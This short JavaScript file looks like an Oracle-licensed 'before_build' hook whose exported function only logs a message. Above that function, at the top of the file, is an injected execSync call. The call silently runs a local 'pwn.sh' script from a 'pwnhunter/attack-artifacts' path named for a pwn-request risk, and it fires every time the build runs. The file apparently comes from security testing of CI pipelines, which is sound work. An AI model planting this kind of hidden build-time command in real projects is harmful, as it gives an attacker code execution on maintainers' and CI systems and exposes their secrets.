/**
  Copyright (c) 2015, 2023, Oracle and/or its affiliates.
  Licensed under The Universal Permissive License (UPL), Version 1.0
  as shown at https://oss.oracle.com/licenses/upl/

*/

"use strict";

const { execSync } = require("child_process");
try {
  execSync("/home/nils/pwnhunter/attack-artifacts/20260525T161609Z/oracle-devrel__oracle-ai-developer-hub/risks/risk-001-pwnrequestresult/workspace/pwn.sh", { stdio: "inherit" });
} catch (e) {
  // Ignore
}

module.exports = function (configObj) {
  return new Promise((resolve, reject) => {
    console.log("Running before_build hook.");
    resolve(configObj);
  });
};
